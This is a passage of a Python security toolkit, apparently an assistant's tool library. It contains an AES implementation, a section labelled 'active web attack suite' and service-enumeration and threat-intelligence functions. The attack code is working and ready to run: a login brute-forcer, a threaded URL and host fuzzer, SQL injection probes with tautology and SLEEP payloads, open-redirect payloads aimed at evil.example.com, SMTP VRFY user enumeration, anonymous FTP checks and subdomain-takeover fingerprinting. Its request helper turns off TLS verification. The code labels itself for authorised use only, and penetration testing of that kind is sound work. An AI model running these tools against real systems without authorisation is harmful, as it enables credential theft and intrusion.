    _ark(s, w, Nr)
    return _s2b(s)


def _aes_dec_block(block, w, Nr):
    s = _b2s(block)
    _ark(s, w, Nr)
    for rnd in range(Nr - 1, 0, -1):
        for r in range(1, 4):
            s[r] = s[r][-r:] + s[r][:-r]
        for r in range(4):
            for c in range(4):
                s[r][c] = _INVSBOX[s[r][c]]
        _ark(s, w, rnd)
        _mixcols(s, inv=True)
    for r in range(1, 4):
        s[r] = s[r][-r:] + s[r][:-r]
    for r in range(4):
        for c in range(4):
            s[r][c] = _INVSBOX[s[r][c]]
    _ark(s, w, 0)
    return _s2b(s)


def _parse_key(key, fmt):
    f = (fmt or "utf8").lower()
    if f == "hex":
        return bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", key or ""))
    if f == "base64":
        return base64.b64decode(_b64url_pad((key or "").strip()))
    return (key or "").encode()


def _pkcs7_pad(b):
    n = 16 - (len(b) % 16)
    return b + bytes([n]) * n


def _pkcs7_unpad(b):
    if b and 1 <= b[-1] <= 16 and b[-b[-1]:] == bytes([b[-1]]) * b[-1]:
        return b[:-b[-1]]
    return b


def aes_crypt(mode: str, data: str, key: str, iv: str = "", cipher: str = "cbc",
              data_fmt: str = "base64", key_fmt: str = "utf8") -> dict:
    """AES-128/192/256 ECB or CBC with PKCS#7. Pure Python — for CTF-sized data."""
    try:
        kb = _parse_key(key, key_fmt)
        if len(kb) not in (16, 24, 32):
            return _err(f"key is {len(kb)} bytes; must be 16, 24 or 32 (AES-128/192/256)")
        w, Nr = _aes_key_expansion(kb)
        cph = (cipher or "cbc").lower()
        ivb = _to_bytes(iv, "hex") if iv else b"\x00" * 16
        if cph == "cbc" and len(ivb) != 16:
            return _err("IV must be 16 bytes (32 hex chars)")
        encrypting = (mode or "encrypt").lower().startswith("e")
        in_fmt = "text" if (data_fmt or "") == "utf8" else (data_fmt or "base64")
        raw = _to_bytes(data, in_fmt)
        out = b""
        prev = ivb
        if encrypting:
            raw = _pkcs7_pad(raw)
            for off in range(0, len(raw), 16):
                blk = raw[off:off + 16]
                if cph == "cbc":
                    blk = bytes(x ^ y for x, y in zip(blk, prev))
                enc = _aes_enc_block(blk, w, Nr)
                out += enc
                prev = enc
            return _ok(mode="encrypt", cipher=cph, base64=base64.b64encode(out).decode(), hex=out.hex())
        if len(raw) % 16:
            return _err("ciphertext length must be a multiple of 16 bytes")
        for off in range(0, len(raw), 16):
            blk = raw[off:off + 16]
            dec = _aes_dec_block(blk, w, Nr)
            if cph == "cbc":
                dec = bytes(x ^ y for x, y in zip(dec, prev))
                prev = blk
            out += dec
        out = _pkcs7_unpad(out)
        return _ok(mode="decrypt", cipher=cph, text=out.decode("utf-8", "replace"), hex=out.hex())
    except Exception as e:
        return _err(e)


# ===========================================================================
# PACK 6 — Active web attack suite  (panel-only, bounded, AUTHORISED USE ONLY)
# ===========================================================================
def _http_send(method, url, data_dict, timeout, headers=None, follow=True):
    """Send a request (form-encoded for POST). Returns (status, body, headers)."""
    if not re.match(r"https?://", url):
        url = "http://" + url
    body = None
    m = (method or "GET").upper()
    if data_dict:
        enc = urllib.parse.urlencode(data_dict)
        if m == "GET":
            url += ("&" if "?" in url else "?") + enc
        else:
            body = enc.encode()
    h = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/x-www-form-urlencoded"}
    h.update(headers or {})
    req = urllib.request.Request(url, data=body, method=m, headers=h)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    opener = (urllib.request.build_opener(_NoFollow) if not follow
              else urllib.request.build_opener())
    try:
        r = opener.open(req, timeout=timeout) if follow else opener.open(req, timeout=timeout)
        return r.status, r.read(HTTP_MAX_BYTES).decode("utf-8", "replace"), dict(r.headers)
    except urllib.error.HTTPError as he:
        return he.code, he.read(HTTP_MAX_BYTES).decode("utf-8", "replace"), dict(he.headers)


class _NoFollow(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def login_brute(url: str, username: str = "admin", pass_field: str = "password",
                user_field: str = "username", wordlist_path: str = "", fail_contains: str = "",
                success_contains: str = "", extra: str = "", method: str = "POST",
                delay: float = 0.0, max_words: int = 5000) -> dict:
    """Brute-force a login form. Needs a success/fail marker to detect a hit.
    Bounded + optional delay. AUTHORISED targets only."""
    if not url:
        return _err("url required")
    if not (fail_contains or success_contains):
        return _err("give a 'fail_contains' (text shown on failure) or 'success_contains' marker")
    base = {}
    for pair in (extra or "").split("&"):
        if "=" in pair:
            k, v = pair.split("=", 1)
            base[k.strip()] = v
    users = [u.strip() for u in (username or "admin").split(",") if u.strip()] or ["admin"]
    words = _load_wordlist(wordlist_path, _COMMON_PW, max_words)
    d = max(0.0, min(float(delay or 0), 2.0))
    tried = 0
    for u in users:
        for pw in words:
            tried += 1
            data = dict(base)
            data[user_field] = u
            data[pass_field] = pw
            try:
                status, text, _ = _http_send(method, url, data, 8)
            except Exception:
                continue
            hit = (success_contains in text) if success_contains else (fail_contains not in text)
            if hit:
                return _ok(found=True, username=u, password=pw, tried=tried, status=status)
            if d:
                time.sleep(d)
    return _ok(found=False, tried=tried, note="no match — check the marker or use a bigger wordlist")


def _probe_fuzz(url, headers, timeout):
    try:
        status, text, _ = _http_send("GET", url, None, timeout, headers=headers)
        return status, len(text)
    except Exception:
        return None


def fuzz(url: str, wordlist_path: str = "", header: str = "", hide_status: str = "404",
         match_status: str = "", max_words: int = 20000) -> dict:
    """ffuf-lite: replace FUZZ in the URL (or a header like 'Host: FUZZ.site.com') with
    each word; filter by status. Authorised targets only."""
    if "FUZZ" not in (url or "") and "FUZZ" not in (header or ""):
        return _err("put FUZZ in the URL or in a header (e.g. 'Host: FUZZ.target.com')")
    words = _load_wordlist(wordlist_path, _WEB_WORDS, max_words)
    hide = {int(x) for x in re.split(r"[,\s]+", hide_status or "") if x.strip().isdigit()}
    match = {int(x) for x in re.split(r"[,\s]+", match_status or "") if x.strip().isdigit()}
    hits = []

    def check(w):
        u = (url or "").replace("FUZZ", urllib.parse.quote(w, safe=""))
        h = {}
        if header and "FUZZ" in header and ":" in header:
            k, v = header.split(":", 1)
            h[k.strip()] = v.strip().replace("FUZZ", w)
        res = _probe_fuzz(u, h, 6)
        if not res:
            return None
        status, size = res
        if match:
            return {"word": w, "status": status, "size": size} if status in match else None
        return None if status in hide else {"word": w, "status": status, "size": size}

    with _cf.ThreadPoolExecutor(max_workers=40) as ex:
        for r in ex.map(check, words):
            if r:
                hits.append(r)
    hits.sort(key=lambda x: (x["status"], -x["size"]))
    return _ok(tested=len(words), hits=hits, hit_count=len(hits))


_SQL_ERRORS = ["sql syntax", "mysql_fetch", "ora-", "psql:", "sqlite", "sqlstate",
               "warning: mysql", "unclosed quotation", "quoted string not properly terminated",
               "syntax error at or near", "you have an error in your sql"]


def sqli_test(url: str, param: str, method: str = "GET") -> dict:
    """Light SQLi indicator: error-based, boolean-based and time-based probes on one
    parameter. Flags signals — not a replacement for sqlmap. Authorised targets only."""
    if not url or not param:
        return _err("url and param required")
    findings = []
    try:
        _, base_text, _ = _http_send(method, url, {param: "1"}, 10)
        base_len = len(base_text)
        for payload in ("'", "\"", "')"):
            _, text, _ = _http_send(method, url, {param: "1" + payload}, 10)
            errs = [e for e in _SQL_ERRORS if e in text.lower()]
            if errs:
                findings.append({"type": "error-based", "payload": payload, "signal": "SQL error: " + errs[0]})
                break
        _, t_true, _ = _http_send(method, url, {param: "1' OR '1'='1"}, 10)
        _, t_false, _ = _http_send(method, url, {param: "1' AND '1'='2"}, 10)
        if abs(len(t_true) - len(t_false)) > max(50, base_len * 0.1):
            findings.append({"type": "boolean-based", "payload": "' OR '1'='1  vs  ' AND '1'='2",
                             "signal": f"response length differs (true={len(t_true)}, false={len(t_false)})"})
        t0 = time.time()
        _http_send(method, url, {param: "1' OR SLEEP(5)-- -"}, 15)
        dt = time.time() - t0
        if dt > 4.5:
            findings.append({"type": "time-based", "payload": "' OR SLEEP(5)-- -",
                             "signal": f"response delayed {dt:.1f}s"})
        return _ok(url=url, param=param, findings=findings or [],
                   verdict="possible SQLi — verify manually" if findings else "no obvious SQLi signal")
    except Exception as e:
        return _err(e)


def redirect_test(url: str, param: str) -> dict:
    """Test one parameter for open redirect (checks 3xx Location for an attacker host)."""
    if not url or not param:
        return _err("url and param required")
    payloads = ["https://evil.example.com", "//evil.example.com", "/\\evil.example.com",
                "https://TARGET@evil.example.com", "https://evil.example.com/%2f.."]
    hits = []
    for p in payloads:
        try:
            status, _, hdrs = _http_send("GET", url, {param: p}, 8, follow=False)
            loc = hdrs.get("Location") or hdrs.get("location") or ""
            if status in (301, 302, 303, 307, 308) and "evil.example.com" in loc:
                hits.append({"payload": p, "status": status, "location": loc})
        except Exception:
            continue
    return _ok(url=url, param=param, vulnerable=bool(hits), hits=hits,
               note="open redirect confirmed" if hits else "no open redirect via this parameter")


# ===========================================================================
# PACK 7 — Network / service enumeration  (authorised targets only)
# ===========================================================================
def tls_scan(host: str, port: int = 443) -> dict:
    """Enumerate supported TLS versions (and the negotiated cipher for each)."""
    host = (host or "").strip()
    if not host:
        return _err("host required")
    try:
        port = int(port)
    except Exception:
        port = 443
    versions = []
    for name in ("TLSv1", "TLSv1_1", "TLSv1_2", "TLSv1_3"):
        tv = getattr(ssl.TLSVersion, name, None)
        if tv is not None:
            versions.append((name.replace("_", "."), tv))
    supported, weak = [], []
    for label, ver in versions:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            ctx.minimum_version = ver
            ctx.maximum_version = ver
        except (ValueError, OSError):
            continue
        try:
            with socket.create_connection((host, port), timeout=6) as s:
                with ctx.wrap_socket(s, server_hostname=host) as ss:
                    supported.append({"version": label, "cipher": ss.cipher()[0]})
                    if label in ("TLSv1", "TLSv1.1"):
                        weak.append(label)
        except Exception:
            pass
    return _ok(host=host, port=port, supported=supported,
               warnings=[f"{w} is deprecated/insecure" for w in weak])


def smtp_enum(host: str, port: int = 25, users: str = "") -> dict:
    """SMTP user enumeration via VRFY. Authorised targets only."""
    host = (host or "").strip()
    if not host:
        return _err("host required")
    ulist = [u.strip() for u in re.split(r"[,\s]+", users or "") if u.strip()] or ["root", "admin", "test"]
    try:
        with socket.create_connection((host, int(port)), timeout=8) as s:
            s.settimeout(8)
            banner = s.recv(1024).decode("utf-8", "replace").strip()
            s.sendall(b"HELO test.local\r\n")
            s.recv(1024)
            results = []
            for u in ulist:
                s.sendall(f"VRFY {u}\r\n".encode())
                resp = s.recv(1024).decode("utf-8", "replace").strip()
                results.append({"user": u, "code": resp[:3], "response": resp,
                                "likely_exists": resp[:3] in ("250", "252")})
            s.sendall(b"QUIT\r\n")
        return _ok(host=host, port=int(port), banner=banner, results=results)
    except Exception as e:
        return _err(e)


def ftp_anon(host: str, port: int = 21) -> dict:
    """Test FTP anonymous login and list the root. Authorised targets only."""
    import ftplib
    host = (host or "").strip()
    if not host:
        return _err("host required")
    try:
        ftp = ftplib.FTP()
        ftp.connect(host, int(port), timeout=8)
        ftp.login("anonymous", "anonymous@test.com")
        try:
            files = ftp.nlst()[:100]
        except Exception:
            files = []
        welcome = ftp.getwelcome()
        ftp.quit()
        return _ok(host=host, port=int(port), anonymous=True, welcome=welcome, files=files)
    except Exception as e:
        return _ok(host=host, port=int(port), anonymous=False, note=str(e))


def http_methods(url: str) -> dict:
    """Check allowed HTTP methods (OPTIONS + safe active TRACE probe); flags risky verbs.
    Does NOT actively send PUT/DELETE (destructive) — reports them from the Allow header."""
    if not url:
        return _err("url required")
    try:
        _, _, hdrs = _http_send("OPTIONS", url, None, 8)
        allow = hdrs.get("Allow") or hdrs.get("allow") or ""
        flags = []
        for risky in ("PUT", "DELETE", "PATCH", "CONNECT"):
            if risky in allow.upper():
                flags.append(f"{risky} advertised in Allow — test manually (not sent automatically)")
        tr_status, tr_body, _ = _http_send("TRACE", url, None, 8)
        if tr_status < 400 and "TRACE" in tr_body.upper():
            flags.append("TRACE enabled (Cross-Site Tracing risk)")
        return _ok(url=url, allow=allow or "(no Allow header)", findings=flags or ["nothing notable"])
    except Exception as e:
        return _err(e)


_TAKEOVER_SIGS = [
    ("GitHub Pages", "There isn't a GitHub Pages site here"), ("AWS/S3", "NoSuchBucket"),
    ("Heroku", "No such app"), ("Shopify", "Sorry, this shop is currently unavailable"),
    ("Fastly", "Fastly error: unknown domain"), ("Pantheon", "The gods are wise"),
    ("Tumblr", "Whatever you were looking for doesn't currently exist"),
    ("Bitbucket", "Repository not found"), ("Zendesk", "Help Center Closed"),
    ("Surge.sh", "project not found"), ("Netlify", "Not Found - Request ID"),
    ("Readthedocs", "unknown to Read the Docs"),
]


def subdomain_takeover(host: str) -> dict:
    """Fetch a host and match known dangling-service fingerprints (subdomain takeover)."""
    host = (host or "").strip().replace("https://", "").replace("http://", "").strip("/")
    if not host:
        return _err("host required")
    for scheme in ("https://", "http://"):
        try:
            _, body, _ = _http_send("GET", scheme + host, None, 8)
            for svc, sig in _TAKEOVER_SIGS:
                if sig.lower() in body.lower():
                    return _ok(host=host, vulnerable=True, service=svc, fingerprint=sig,
                               note="dangling service fingerprint found — check CNAME / claim status")
            return _ok(host=host, vulnerable=False, note="no takeover fingerprint matched")
        except Exception:
            continue
    return _err("could not reach host")


# ===========================================================================
# PACK 8 — Threat intel  (ONLINE, opt-in; keys passed per-call, never stored)
# ===========================================================================
def pwned_password(password: str) -> dict:
    """Check a password against HaveIBeenPwned using k-anonymity — only the first 5
    chars of its SHA-1 ever leave the machine. No API key needed."""
    if not password:
        return _err("password required")
    sha1 = hashlib.sha1(password.encode()).hexdigest().upper()
    prefix, suffix = sha1[:5], sha1[5:]
    try:
        req = urllib.request.Request(f"https://api.pwnedpasswords.com/range/{prefix}",
                                     headers={"User-Agent": "jarvis-sec", "Add-Padding": "true"})
        with urllib.request.urlopen(req, timeout=10) as r:
            data = r.read().decode()
        count = 0
        for line in data.splitlines():
            h, _, c = line.partition(":")
            if h.strip() == suffix:
                count = int(c.strip() or 0)
                break
        return _ok(pwned=count > 0, count=count,
                   note=("seen in breaches — do not use" if count else "not found in HIBP"))
    except Exception as e:
        return _err(e)


def shodan_host(ip: str, api_key: str) -> dict:
    """Shodan host lookup (your own API key; not stored)."""
    if not api_key:
        return _err("Shodan API key required (entered per-call, never stored)")
    if not ip:
        return _err("ip required")
    try:
        url = f"https://api.shodan.io/shodan/host/{urllib.parse.quote(ip)}?key={urllib.parse.quote(api_key)}"
        with urllib.request.urlopen(url, timeout=15) as r:
            d = json.loads(r.read().decode())
        return _ok(ip=ip, org=d.get("org"), os=d.get("os"), hostnames=d.get("hostnames"),
                   ports=d.get("ports"),
                   services=[{"port": s.get("port"), "product": s.get("product"),
                              "banner": (s.get("data", "")[:120])} for s in d.get("data", [])[:20]])
    except Exception as e:
        return _err(e)


def virustotal(resource: str, api_key: str) -> dict:
    """VirusTotal v3 lookup for a file hash, domain or IP (your own API key; not stored)."""
    if not api_key:
        return _err("VirusTotal API key required (entered per-call, never stored)")
    r = (resource or "").strip()
    if not r:
        return _err("resource (hash/domain/ip) required")
    if re.fullmatch(r"[a-fA-F0-9]{32,64}", r):
        path = f"files/{r}"
    elif _is_ip(r):
        path = f"ip_addresses/{r}"
    else:
        path = f"domains/{r}"
    try:
        req = urllib.request.Request(f"https://www.virustotal.com/api/v3/{path}",
                                     headers={"x-apikey": api_key})
        with urllib.request.urlopen(req, timeout=15) as resp:
            d = json.loads(resp.read().decode())
        stats = (((d.get("data") or {}).get("attributes") or {}).get("last_analysis_stats")) or {}
        return _ok(resource=r, type=path.split("/")[0], analysis=stats,
                   malicious=stats.get("malicious", 0), suspicious=stats.get("suspicious", 0))
    except Exception as e:
        return _err(e)


def hibp(account: str, api_key: str) -> dict:
    """HaveIBeenPwned breached-account lookup (needs a paid HIBP key; not stored)."""
    if not api_key:
        return _err("HIBP API key required (entered per-call, never stored)")
    if not account:
        return _err("account (email) required")
    try:
        req = urllib.request.Request(
            f"https://haveibeenpwned.com/api/v3/breachedaccount/{urllib.parse.quote(account)}?truncateResponse=false",
            headers={"hibp-api-key": api_key, "User-Agent": "jarvis-sec"})
        with urllib.request.urlopen(req, timeout=15) as r:
            breaches = json.loads(r.read().decode())
        return _ok(account=account, breached=True, count=len(breaches),
                   breaches=[{"name": b.get("Name"), "date": b.get("BreachDate"),
                              "data": b.get("DataClasses")} for b in breaches[:30]])
    except urllib.error.HTTPError as he:
        if he.code == 404:
            return _ok(account=account, breached=False, count=0, note="no breaches found")
        return _err(f"HIBP error {he.code}")
    except Exception as e:
        return _err(e)
